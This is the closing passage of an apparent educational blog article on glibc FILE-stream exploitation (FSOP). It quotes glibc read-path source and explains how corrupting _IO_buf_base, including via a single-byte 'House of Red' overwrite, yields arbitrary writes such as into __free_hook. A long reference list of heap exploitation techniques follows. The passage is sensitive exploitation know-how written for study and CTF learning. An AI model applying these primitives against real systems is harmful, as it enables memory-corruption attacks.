  count = _IO_SYSREAD (fp, fp->_IO_buf_base,
		       fp->_IO_buf_end - fp->_IO_buf_base);
...

  fp->_IO_read_end += count;
...

```

If you paid attention until now you should understand exactly what this function does.

If we manage to corrupt `_IO_buf_base` to, say, the address of `__free_hook`, the next time `_IO_file_underflow` is called, it will read `fp->_IO_buf_end - fp->_IO_buf_base` into `__free_hook`.

Let's look at the conditions for this:

- `_fileno` = 0

- `!(fp->_flags & _IO_NO_READS)`

- `_IO_read_ptr >= _IO_read_end`

- `lock` is a valid address

### _IO_file_xsgetn

Now the function `_IO_file_xsgetn` is the one that has both a destination and a count of bytes it's mean to read. That's why `fread` is the one that calls it.

```c
_IO_file_xsgetn (_IO_FILE *fp, void *data, _IO_size_t n)
{
  _IO_size_t want, have;
  _IO_ssize_t count;
  char *s = data;

  want = n;

  if (fp->_IO_buf_base == NULL)
    {
      /* Maybe we already have a push back pointer.  */
      if (fp->_IO_save_base != NULL)
	{
	  free (fp->_IO_save_base);
	  fp->_flags &= ~_IO_IN_BACKUP;
	}
      _IO_doallocbuf (fp);
    }

  while (want > 0)
    {
      have = fp->_IO_read_end - fp->_IO_read_ptr;
      if (want <= have)
	{
	  memcpy (s, fp->_IO_read_ptr, want);
	  fp->_IO_read_ptr += want;
	  want = 0;
	}
      else
	{
	  if (have > 0)
	    {
	      s = __mempcpy (s, fp->_IO_read_ptr, have);
	      want -= have;
	      fp->_IO_read_ptr += have;
	    }

	  /* Check for backup and repeat */
	  if (_IO_in_backup (fp))
	    {
	      _IO_switch_to_main_get_area (fp);
	      continue;
	    }

	  /* If we now want less than a buffer, underflow and repeat
	     the copy.  Otherwise, _IO_SYSREAD directly to
	     the user buffer. */
	  if (fp->_IO_buf_base
	      && want < (size_t) (fp->_IO_buf_end - fp->_IO_buf_base))
	    {
	      if (__underflow (fp) == EOF)
		break;

	      continue;
	    }

	  /* These must be set before the sysread as we might longjmp out
	     waiting for input. */
	  _IO_setg (fp, fp->_IO_buf_base, fp->_IO_buf_base, fp->_IO_buf_base);
	  _IO_setp (fp, fp->_IO_buf_base, fp->_IO_buf_base);

	  /* Try to maintain alignment: read a whole number of blocks.  */
	  count = want;
	  if (fp->_IO_buf_base)
	    {
	      _IO_size_t block_size = fp->_IO_buf_end - fp->_IO_buf_base;
	      if (block_size >= 128)
		count -= want % block_size;
	    }

	  count = _IO_SYSREAD (fp, s, count);
	  ...
	  
...
```

Here the `_IO_SYSREAD` call is issued to `data`. This path skips the read buffers since we know exactly how much we need to read. Especially if it's a lot of bytes; just issuing a syscall is more efficient in this case.

But it does call `__underflow` in the case the `_IO_buf`'s size is bigger than `want`, going back to our original scenario.

### House of Red

This is just like the previous null byte overwrite. Except it's named "House of Red" from what I've seen.

In the case of reading, we're overwriting the LSB of `_IO_buf_base`. That's going to allow us to hijack a bunch of FILE pointers that come before `shortbuf` in memory.

We can leverage that to overwrite `_IO_read_end` and `_IO_read_ptr` again, leading to `_IO_new_file_underflow` getting called again (keeping in mind the `fp->_IO_read_end += count;` operation after the read).

And we can also set `_IO_buf_end` and `_IO_buf_base` again, moving our next arbitrary write elsewhere.

Quite a powerful primitive for a single byte!

---

If somehow you've reached this part of the article, thank you for reading, and I hope this helped you understand a little about FILE structures and FSOP ;)


## Sources

Great thanks to all of the authors of these articles, pages and documents.

- the glibc source code :)

> https://elixir.bootlin.com/glibc/

- how file streams work

> https://gsec.hitb.org/materials/sg2018/WHITEPAPERS/FILE%2520Structures%2520-%2520Another%2520Binary%2520Exploitation%2520Technique%2520-%2520An-Jie%2520Yang.pdf
>
>https://nasm.re/posts/filestream/

- house of error

> https://github.com/un1c0rn-the-pwnie/FSOPAgain

- _IO_str_jumps 

> first post-2.23 article I ever read!
>
> https://ctf-wiki.mahaloz.re/pwn/linux/io_file/exploit-in-libc2.24/ 
>
> https://firmianay.gitbook.io/ctf-all-in-one/4_tips/4.13_io_file#zui-xin-dong-tai


- house of apple

> https://www.roderickchan.cn/zh-cn/house-of-apple-%E4%B8%80%E7%A7%8D%E6%96%B0%E7%9A%84glibc%E4%B8%ADio%E6%94%BB%E5%87%BB%E6%96%B9%E6%B3%95-3/
>
> https://www.roderickchan.cn/zh-cn/house-of-apple-%E4%B8%80%E7%A7%8D%E6%96%B0%E7%9A%84glibc%E4%B8%ADio%E6%94%BB%E5%87%BB%E6%96%B9%E6%B3%95-2/
>
> https://www.roderickchan.cn/zh-cn/house-of-apple-%E4%B8%80%E7%A7%8D%E6%96%B0%E7%9A%84glibc%E4%B8%ADio%E6%94%BB%E5%87%BB%E6%96%B9%E6%B3%95-1/
>
> https://niftic.ca/posts/fsop/#interesting-code-paths
>
> https://ian.nl/blog/htb-love-letter-house-of-apple-fsop#use-the-real-object-object
>
> https://github.com/jazho76/house_of_apple_2


- house of cat

> https://zikh26.github.io/posts/7de5a5b7.html

- pointer guards & TLS

> https://angelica.gitbook.io/hacktricks/binary-exploitation/common-binary-protections-and-bypasses/libc-protections
> 
> https://chao-tic.github.io/blog/2018/12/25/tls#:~:text=The%20dtv%20t%20is%20a%20member%20variable%20of%20tcbheader_t,%20which

- exit handlers

> https://m101.github.io/binholic/2017/05/20/notes-on-abusing-exit-handlers.html

- house of corrosion

> https://github.com/CptGibbon/House-of-Corrosion
>
> https://gentillejourney.com/pwn/house-of-corrosion.html

- house of pig

> https://medium.com/@ContentSombre/linux-advanced-heap-exploitation-house-of-pig-full-poc-500a40763f63
>
> https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/house-of-pig/

- house of emma

> https://4xura.com/binex/pwn-heap-exploitation-house-of-emma/

- house of obstack

> https://gentillejourney.com/pwn/house-of-obstack.html

- house of snake

> https://www.cnblogs.com/7resp4ss/p/17300224.html#house_of_snake%E4%B8%80%E6%9D%A1%E9%AB%98%E7%89%88%E6%9C%ACglibc-io%E8%B0%83%E7%94%A8%E9%93%BE

- house of red

> https://robertchen.cc/blog/2020/06/28/house-of-red?source=post_page-----64fc646bd6d6------------------------------------------

- multiple exploits

> https://www.roderickchan.cn/zh-cn/2023-02-27-house-of-all-about-glibc-heap-exploitation/#224-house-of-obstack
>
> https://cloud.tencent.com/developer/article/2215848

- arbitrary read & write

> https://kileak.github.io/posts/fsop-tricks/#arbitrary-read


